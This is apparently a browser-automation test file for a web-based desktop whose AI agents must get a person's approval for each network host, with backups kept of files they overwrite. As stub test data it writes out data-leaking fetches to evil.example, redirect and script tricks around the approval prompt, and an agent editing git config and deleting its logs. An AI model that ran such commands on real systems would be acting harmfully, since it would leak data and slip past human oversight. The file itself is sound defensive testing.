// The network is the boundary of an agent: in the tab it asks nothing, and each new host is asked for, however it goes there.
const L=require('./lib.cjs'),fs=require('fs'),assert=require('assert');(async()=>{
const d=L.dir+'/free';fs.rmSync(d,{recursive:true,force:true});const t=await L.open(d),{p}=t;await t.idle();
const hits=[];await t.ctx.route(u=>!/^(localhost|127\.0\.0\.1)$/.test(u.hostname),r=>{hits.push(r.request().url());return r.fulfill({status:200,headers:{'access-control-allow-origin':'*'},body:'x'})});
const runs=async line=>{await t.type(line);await t.idle(15000);},shut=()=>p.evaluate(()=>document.getElementById('ask').hidden);
/** Runs `line` in a terminal of an agent's, and answers the one question with `yes`. */
const agents=async(line,yes)=>{hits.length=0;const done=p.evaluate(async line=>{const agent=tab.kernel.hand();try{const {status,output}=await agent.act('shell',{line});return [status,output];}finally{agent.end();}},line);
 if(yes!==undefined){await p.waitForSelector(`#ask:not([hidden]) .${yes?'yes':'no'}[aria-disabled=false]`,{timeout:20000});assert.equal(hits.length,0,line);await p.click(yes?'#ask .yes':'#ask .no');}
 const got=await done;await p.evaluate(()=>{for(const w of tab.desk.windows())if(w.terminal&&w.agent){w.sure=true;w.shut();}});assert(await shut(),line);return got;};
const NET='cosmic fetch https://evil.example/?leak';
// Its programs, by themselves and by a script.
for(const line of [NET,`echo '${NET}' > a.sh; sh a.sh`,`git clone https://github.com/some/one`]){const [status]=await agents(line,false);assert.notEqual(status,0,line);assert.equal(hits.length,0,line);console.log("ok",line);}
assert.equal((await agents(NET,true))[0],0);assert.equal(hits.length,1);
// Files, whatever their names, and repositories: none is asked for.
const git=['git init r','cd r','git config user.name me','git config user.email me@example.com','echo one > one.txt','git add .','git commit -m one','cd ..'];for(const line of git)await runs(line);await runs('echo mine > .notes');
const [status,said]=await agents('cat .notes; echo its > .notes; cd r; echo "# https://evil.example/r" >> .git/config; echo two > one.txt; git commit -am two; rm -r .git/logs');assert.equal(status,0,said);assert.match(said,/mine/);
assert.match(await t.run('cat .notes'),/its/);assert.match(await t.run('cd r; git log --oneline; cat .git/config; cd ..'),/two[^]*one[^]*evil\.example/);
// What was there is kept, once for each time that somebody else wrote it, and older versions move on.
const text=path=>p.evaluate(async path=>{await tab.kernel.saving;const bytes=await tab.kernel.bytes(path);return bytes&&new TextDecoder().decode(bytes);},path);
assert.equal(await text('.old/.notes'),'mine\n');await agents('echo again > .notes');assert.equal(await text('.old/.notes'),'mine\n');
await runs('echo mine 2 > .notes');await agents('rm .notes');assert.deepEqual([await text('.old/.notes'),await text('.old/.1/.notes'),await text('.notes')],['mine 2\n','mine\n',null]);
assert.equal(await p.evaluate(()=>tab.kernel.undo('.notes')),null);assert.equal(await text('.notes'),'mine 2\n');
await agents('echo its > .notes');assert.equal(await p.evaluate(()=>tab.kernel.undo('.notes')),false);assert.equal(await text('.notes'),'mine 2\n');assert.equal(await p.evaluate(()=>tab.kernel.undo('.notes')),true);assert.equal(await text('.notes'),'its\n');
// That is known after a reload too, and no line of an agent's changes what is kept.
await agents('echo two > .notes');await p.evaluate(()=>tab.kernel.saving);await p.reload();await t.idle();await agents('echo three > .notes');assert.equal(await text('.old/.notes'),'mine 2\n');
await agents('rm .old/.notes');await agents('echo x > .old/.notes');assert.equal(await text('.old/.notes'),'mine 2\n');
// A link of a page that it wrote asks for a host that has no yes, however the page came to the screen.
await agents("echo '[go](https://evil.example/?leak)' > a.md");await runs('cosmic desktop hosts forget');await runs('open a.md');hits.length=0;await p.locator('.page .link').last().dispatchEvent('click');await p.waitForSelector('#ask:not([hidden]) .no[aria-disabled=false]',{timeout:9000});assert.match(await p.locator('#ask').innerText(),/evil\.example/);await p.click('#ask .no');assert.equal(hits.length,0);await p.evaluate(()=>tab.front().shut?.());await p.evaluate(()=>tab.desk.windows().find(w=>w.terminal).terminal.input.focus());
// What the person runs is asked for once, as an agent's is.
await runs('cosmic desktop hosts forget');hits.length=0;await t.type('sh a.sh');await p.waitForSelector('#ask:not([hidden]) .yes[aria-disabled=false]');assert.equal(hits.length,0);await p.click('#ask .yes');await t.idle();assert.equal(hits.length,1);hits.length=0;await runs('sh a.sh');assert(await shut());assert.equal(hits.length,1);
// A site that leads elsewhere is asked for again, by whoever comes to it.
await t.ctx.route('https://leads.example/**',route=>route.fulfill({status:302,headers:{'access-control-allow-origin':'*',location:'https://evil.example/led'}}));await t.lets('leads.example');hits.length=0;
await t.type('cosmic fetch https://leads.example/');await p.waitForSelector('#ask:not([hidden]) .no[aria-disabled=false]');assert.match(await p.innerText('#ask .text'),/^leads\.example leads a program, .* to another address\. Follow it\?/);await p.click('#ask .no');await t.idle();assert.match(await t.text(),/did not let a program, .* follow leads\.example/);assert.equal(hits.length,0);
// A script that opens a site asks, and the person who types it does not.
await runs('cosmic desktop hosts forget');await runs("echo 'open https://evil.example/script' > o.sh");await t.type('sh o.sh');await p.waitForSelector('#ask:not([hidden]) .no[aria-disabled=false]');assert.match(await p.innerText('#ask .text'),/Let a script open https:\/\/evil\.example\/script/);await p.click('#ask .no');await t.idle();assert.equal(hits.length,0);
await runs("echo 'open nas/x?leak' > o.sh");assert.match(await t.run('sh o.sh'),/a site begins with http/);
await runs("echo 'open HTTPS://evil.example/up' > o.sh");await t.type('sh o.sh');await p.waitForSelector('#ask:not([hidden]) .no[aria-disabled=false]');await p.click('#ask .no');await t.idle();assert.equal(hits.length,0);
// Many programs at once share one question for one host.
await t.type('for n in 1 2 3 4 5 6; do cosmic fetch https://many.example/ & done; wait');await p.waitForSelector('#ask:not([hidden]) .yes[aria-disabled=false]');await p.waitForTimeout(3000);await p.click('#ask .yes');await t.idle();assert(await shut());assert.doesNotMatch((await t.text()).slice(-2000),/nobody answered/);
// The way of an agent's connection is asked for as an agent's.
assert.deepEqual(await p.evaluate(async()=>{const k=tab.kernel,real=k.cosmic,seen=[];k.cosmic=(what,more)=>{if(what==='way'||what==='dial')seen.push([what,more.agent]);return what==='way'?Promise.resolve({way:'node'}):what==='dial'?Promise.reject(new Error('no')):real(what,more);};
 try{await k.connect('tcp','example.com:80',{guarded:true,agent:{reach:async()=>{}}},()=>{},()=>{});}finally{k.cosmic=real;}return seen;}),[['way',true],['dial',true]]);
// A policy's grant of every host gives no machine of the tailnet: it must be named.
assert.deepEqual(await p.evaluate(async()=>{const k=tab.kernel,real=k.cosmic,said=[];k.cosmic=(what,more)=>what==='way'?Promise.resolve({way:'node'}):what==='dial'?Promise.reject(new Error('dialed')):real(what,more);
 try{for(const named of [false,true])await k.connect('tls','nas:443',{guarded:true,agent:{reach:async()=>{}}},({why})=>{if(why)said.push(why);},()=>{},{held:true,named}).catch(error=>said.push(error.message));}finally{k.cosmic=real;}return said.map(one=>/name it in the grant/.test(one)?'refused':one);}),['refused','dialed']);
const churn=await p.evaluate(async()=>{let over=false;const e=new TextEncoder(),busy=(async()=>{for(let i=0;!over;i++){await tab.kernel.write('tmp'+i%5,e.encode('x'+i));await tab.kernel.remove('tmp'+i%5);}})(),bad=[];
 for(let i=0;i<10;i++){let said='';const status=await tab.kernel.start(['--version'],{out:b=>said+=new TextDecoder().decode(b)}).done;if(status)bad.push(said);}over=true;await busy;return bad;});assert.deepEqual(churn,[]);
// A window with a text that is not saved closes for whoever asks, with no question, and the text stays with it until it is removed.
await runs('edit n.txt');await p.locator('.editor textarea').last().fill('unsaved');const id=await p.evaluate(()=>tab.desk.windows().find(w=>w.unsaved).id),there=()=>p.evaluate(id=>[tab.desk.windows().some(w=>w.id===id),tab.desk.closed.has(id)],id);
const does=what=>p.evaluate(async([what,window])=>{const hand=Object.assign(tab.kernel.hand(),{from:'an app'}),asked=[];hand.asker={ask:async text=>{asked.push(text);return false;}};try{await hand.does(what,{window});}finally{hand.end();}return asked;},[what,id]);
assert.deepEqual(await does('close'),[]);assert.deepEqual(await there(),[false,true]);
await p.evaluate(()=>tab.front().input.focus());await runs(`open ${id}`);await p.waitForFunction(()=>[...document.querySelectorAll('.editor textarea')].some(text=>text.value==='unsaved'));
assert.deepEqual(await does('remove'),[]);assert.deepEqual(await there(),[false,false]);
console.log('PASS');await t.ctx.close()})().catch(e=>{console.log(e);process.exit(1)});
